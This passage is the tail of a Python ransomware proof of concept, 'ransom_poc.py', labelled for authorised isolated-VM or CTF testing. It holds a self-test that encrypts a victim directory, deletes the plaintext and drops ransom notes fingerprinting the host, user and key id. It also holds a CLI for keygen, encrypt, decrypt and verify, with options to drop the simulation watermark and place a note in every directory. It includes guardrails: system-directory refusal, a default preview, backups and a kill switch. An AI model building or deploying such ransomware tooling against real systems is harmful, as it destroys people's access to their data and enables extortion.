    check("tree_built", all(r in orig for r in included + excluded + ["outside_link.txt"]),
          f"{len(orig)} entries, {len(included)} to encrypt")

    # ---- keygen ----
    rc, out = run_cli(["keygen", "--out-dir", keys])
    priv = os.path.join(keys, "master_private.pem")
    pub = os.path.join(keys, "master_public.pem")
    check("keygen", rc == 0 and os.path.exists(priv) and os.path.exists(pub),
          f"rc={rc}")
    check("private_key_mode", os.stat(priv).st_mode & 0o777 == 0o600,
          oct(os.stat(priv).st_mode & 0o777))
    kid = ""
    for line in out.splitlines():
        if "key id:" in line:
            kid = line.split("key id:")[-1].strip()
    check("key_id_printed", len(kid) == 16, kid)

    # ---- 安全护栏 ----
    for bad in ("/", "/etc"):
        rc, out = run_cli(["encrypt", "--target", bad, "--pubkey", pub, "--yes"])
        check(f"safety_refuses_{bad.strip('/') or 'root'}", rc == 2 and "拒绝" in out,
              f"rc={rc}")

    # ---- dry-run 不改盘 ----
    rc, out = run_cli(["encrypt", "--target", victim, "--pubkey", pub,
                       "--max-size", "65536", "--dry-run"])
    locked_after_dry = [p for p in collect_locked(victim)]
    check("dry_run_no_changes", rc == 0 and not locked_after_dry
          and os.path.exists(os.path.join(victim, "docs/report.txt")),
          f"rc={rc}, locked={len(locked_after_dry)}")

    # ---- 真正的加密 ----
    rc, out = run_cli([
        "encrypt", "--target", victim, "--pubkey", pub, "--yes",
        "--max-size", "65536", "--note-per-dir",
        "--backup-dir", backups,
    ])
    check("encrypt_rc", rc == 0, f"rc={rc}")

    locked = collect_locked(victim)
    locked_rel = {os.path.relpath(p, victim)[:-7] for p in locked}
    check("encrypted_set", locked_rel == set(included),
          f"{len(locked_rel)} locked == {len(included)} expected")
    check("originals_removed",
          all(not os.path.exists(os.path.join(victim, r)) for r in included),
          "all plaintext paths gone")

    # 排除项保持不变
    excl_ok = True
    excl_detail = []
    post = _snapshot(victim)
    for r in excluded:
        a, b = orig[r], post.get(r)
        if b is None or a.get("sha256") != b.get("sha256") or a["size"] != b["size"]:
            excl_ok = False
            excl_detail.append(r)
    link_ok = (post.get("outside_link.txt", {}).get("kind") == "link")
    check("exclusions_untouched", excl_ok and link_ok,
          "7 excluded + symlink" if excl_ok and link_ok else ",".join(excl_detail))
    check("symlink_skipped", link_ok, "outside_link.txt still a symlink")

    # 备份完整（无需私钥即可恢复）
    backup_ok = True
    for r in included:
        bp = os.path.join(backups, r)
        if not os.path.exists(bp):
            backup_ok = False
            break
        data = open(bp, "rb").read()
        if hashlib.sha256(data).hexdigest() != orig[r]["sha256"]:
            backup_ok = False
            break
    check("backup_byte_identical", backup_ok,
          f"{len(included)} files copied before encryption")

    # 密文不可读
    readable = []
    for r in included:
        lp = os.path.join(victim, r + ".locked")
        blob = open(lp, "rb").read()
        if marker_b in blob:
            readable.append(r + " (marker)")
        d = orig[r]["data"]
        if len(d) >= 16 and d in blob:
            readable.append(r + " (plaintext)")
        if not blob.startswith(MAGIC):
            readable.append(r + " (bad magic)")
    check("ciphertext_unreadable", not readable,
          "no marker/plaintext in any .locked" if not readable else ",".join(readable))

    # 勒索信 + 指纹
    notes = []
    for dp, dn, fn in os.walk(victim):
        for f in fn:
            if f.startswith(NOTE_PREFIX) and f.endswith(".txt"):
                notes.append(os.path.join(dp, f))
    note_text = open(notes[0], "r", encoding="utf-8").read() if notes else ""
    fp_ok = (socket.gethostname() in note_text and get_user() in note_text
             and str(len(included)) in note_text and kid in note_text
             and "SIMULATION" in note_text)
    check("ransom_note_fingerprint", bool(notes) and fp_ok,
          f"{len(notes)} notes; host/user/count/simulation present")
    check("note_per_dir", len(notes) >= 4, f"{len(notes)} notes in tree")

    manifest_path = os.path.join(victim, MANIFEST_NAME)
    man = json.load(open(manifest_path, encoding="utf-8")) if os.path.exists(manifest_path) else {}
    check("manifest", len(man.get("files", [])) == len(included)
          and man.get("note_id", "").startswith("RN-"),
          f"entries={len(man.get('files', []))}, note_id={man.get('note_id')}")

    # ---- 错私钥：必须整体拒绝，且不写任何文件 ----
    rc, out = run_cli(["keygen", "--out-dir", wrong_keys])
    wrong_priv = os.path.join(wrong_keys, "master_private.pem")
    locked_before = len(collect_locked(victim))
    rc, out = run_cli(["decrypt", "--target", victim, "--privkey", wrong_priv])
    locked_after = len(collect_locked(victim))
    plain_after = os.path.exists(os.path.join(victim, "docs/report.txt"))
    check("wrong_key_rejected", rc == 3 and "key id" in out.lower(),
          f"rc={rc}")
    check("wrong_key_no_writes", locked_after == locked_before and not plain_after,
          f"locked {locked_before}->{locked_after}, plaintext={plain_after}")

    # ---- 篡改：GCM 认证必须失败，且不写出文件 ----
    os.makedirs(os.path.join(tamper, "docs"))
    src = os.path.join(victim, "docs/report.txt.locked")
    dst = os.path.join(tamper, "docs/report.txt.locked")
    shutil.copy2(src, dst)
    blob = bytearray(open(dst, "rb").read())
    blob[-1] ^= 0xFF
    open(dst, "wb").write(blob)
    rc, out = run_cli(["decrypt", "--target", tamper, "--privkey", priv])
    check("tamper_detected", rc == 1 and "认证失败" in out and
          not os.path.exists(os.path.join(tamper, "docs/report.txt")),
          f"rc={rc}, no plaintext written")

    # ---- verify：正确私钥全通过 ----
    rc, out = run_cli(["verify", "--target", victim, "--privkey", priv])
    check("verify_ok", rc == 0 and f"可恢复   : {len(included)}" in out, f"rc={rc}")
    rc, out = run_cli(["verify", "--target", victim, "--privkey", wrong_priv])
    check("verify_wrong_key", rc == 3, f"rc={rc}")

    # ---- 正确解密 ----
    rc, out = run_cli(["decrypt", "--target", victim, "--privkey", priv, "--verbose"])
    check("decrypt_rc", rc == 0, f"rc={rc}")
    check("locked_removed", not collect_locked(victim), "0 .locked left")

    byte_ok = True
    meta_ok = True
    missing = []
    for r in included:
        p = os.path.join(victim, r)
        if not os.path.exists(p):
            byte_ok = False
            missing.append(r)
            continue
        data = open(p, "rb").read()
        if hashlib.sha256(data).hexdigest() != orig[r]["sha256"] or data != orig[r]["data"]:
            byte_ok = False
            missing.append(r + " (diff)")
    check("bytes_identical", byte_ok,
          f"{len(included)} files byte-for-byte" if byte_ok else ",".join(missing))
    check("empty_file_preserved",
          os.path.getsize(os.path.join(victim, "docs/empty.txt")) == 0, "0 B")
    mode = stat.S_IMODE(os.stat(os.path.join(victim, "docs/report.txt")).st_mode)
    check("mode_restored", mode == 0o640, oct(mode))
    mt = int(os.stat(os.path.join(victim, "docs/report.txt")).st_mtime)
    check("mtime_restored", mt == 1600000000, str(mt))

    # 排除项在解密后仍不变
    post2 = _snapshot(victim)
    excl2 = all(orig[r].get("sha256") == post2.get(r, {}).get("sha256") for r in excluded)
    check("exclusions_still_untouched", excl2 and
          post2.get("outside_link.txt", {}).get("kind") == "link", "")

    # 清理 note / manifest
    leftovers = []
    for dp, dn, fn in os.walk(victim):
        for f in fn:
            if f.startswith(NOTE_PREFIX) or f == MANIFEST_NAME:
                leftovers.append(f)
    check("artifacts_cleaned", not leftovers, f"{len(leftovers)} left")

    # 备份仍在且仍与原文一致
    backup_ok2 = all(
        hashlib.sha256(open(os.path.join(backups, r), "rb").read()).hexdigest()
        == orig[r]["sha256"] for r in included
    )
    check("backup_survives_decrypt", backup_ok2, "restore-from-backup path intact")

    # 幂等：再解密一次
    rc, out = run_cli(["decrypt", "--target", victim, "--privkey", priv])
    check("decrypt_idempotent", rc == 0 and "未找到 .locked" in out, f"rc={rc}")

    # ---- 结果 ----
    passed = sum(1 for _, ok, _ in results if ok)
    total = len(results)
    print("\n" + "=" * 62)
    if passed == total:
        print(f"SELFTEST PASSED {passed}/{total}")
    else:
        print(f"SELFTEST FAILED {passed}/{total}")
        for name, ok, detail in results:
            if not ok:
                print(f"  FAILED: {name} — {detail}")
    print(f"artifacts: {work}")
    print("=" * 62)
    return 0 if passed == total else 1


# --------------------------------------------------------------------------- #
# CLI
# --------------------------------------------------------------------------- #

def build_parser() -> argparse.ArgumentParser:
    ap = argparse.ArgumentParser(
        prog="ransom_poc.py",
        description="授权测试用勒索软件 PoC（隔离 VM / CTF）。默认只预演。",
    )
    ap.add_argument("--version", action="version", version=f"%(prog)s {VERSION}")
    sub = ap.add_subparsers(dest="cmd", required=True)

    kg = sub.add_parser("keygen", help="生成 RSA-2048 密钥对")
    kg.add_argument("--out-dir", default="keys")
    kg.add_argument("--passphrase", default=None, help="私钥口令（可选）")
    kg.add_argument("--force", action="store_true")
    kg.set_defaults(func=cmd_keygen)

    en = sub.add_parser("encrypt", help="加密目标目录（需 --yes 才执行）")
    en.add_argument("--target", required=True)
    en.add_argument("--pubkey", required=True)
    en.add_argument("--max-size", type=parse_size, default=DEFAULT_MAX_SIZE,
                    help="单文件大小上限，默认 8MiB（支持 64K/8M）")
    en.add_argument("--max-files", type=int, default=DEFAULT_MAX_FILES)
    en.add_argument("--include-hidden", action="store_true",
                    help="不排除隐藏文件/目录（默认排除）")
    en.add_argument("--note-per-dir", action="store_true",
                    help="在每个含密文的目录也放一份勒索信")
    en.add_argument("--note-template", default=None)
    en.add_argument("--backup-dir", default=None,
                    help="加密前把原文件复制到该目录（不得位于 target 内）")
    en.add_argument("--dry-run", action="store_true")
    en.add_argument("--yes", action="store_true", help="确认真实加密")
    en.add_argument("--simulation", action=argparse.BooleanOptionalAction,
                    default=True, help="勒索信加演练水印（默认开）")
    en.add_argument("--stop-after", type=float, default=0,
                    help="秒数上限，到时停止（kill switch）")
    en.add_argument("--verbose", action="store_true")
    en.add_argument("--force", action="store_true",
                    help="允许 target 包含本工具自身（不绕过系统目录保护）")
    en.set_defaults(func=cmd_encrypt)

    de = sub.add_parser("decrypt", help="用私钥恢复（先 key-id 预检）")
    de.add_argument("--target", required=True)
    de.add_argument("--privkey", required=True)
    de.add_argument("--passphrase", default=None)
    de.add_argument("--dry-run", action="store_true",
                    help="全量内存校验但不写盘")
    de.add_argument("--overwrite", action="store_true")
    de.add_argument("--keep-notes", action="store_true",
                    help="保留勒索信/manifest 不清理")
    de.add_argument("--verbose", action="store_true")
    de.set_defaults(func=cmd_decrypt)

    ve = sub.add_parser("verify", help="只校验可解密性，不写盘")
    ve.add_argument("--target", required=True)
    ve.add_argument("--privkey", required=True)
    ve.add_argument("--passphrase", default=None)
    ve.add_argument("--verbose", action="store_true")
    ve.set_defaults(func=cmd_verify)

    st = sub.add_parser("selftest", help="完整自测（造假数据 -> 加密 -> 解密）")
    st.add_argument("--workdir", default=None, help="自测产物目录，默认脚本目录")
    st.set_defaults(func=cmd_selftest)

    return ap


def main(argv=None) -> int:
    ap = build_parser()
    args = ap.parse_args(argv)
    try:
        return int(args.func(args) or 0)
    except SystemExit as exc:
        code = exc.code
        if isinstance(code, str):
            print(code, file=sys.stderr)
            return 2
        return int(code) if isinstance(code, int) else 2
    except KeyboardInterrupt:
        print("\n[!] 已中断。", file=sys.stderr)
        return 130


if __name__ == "__main__":
    sys.exit(main())
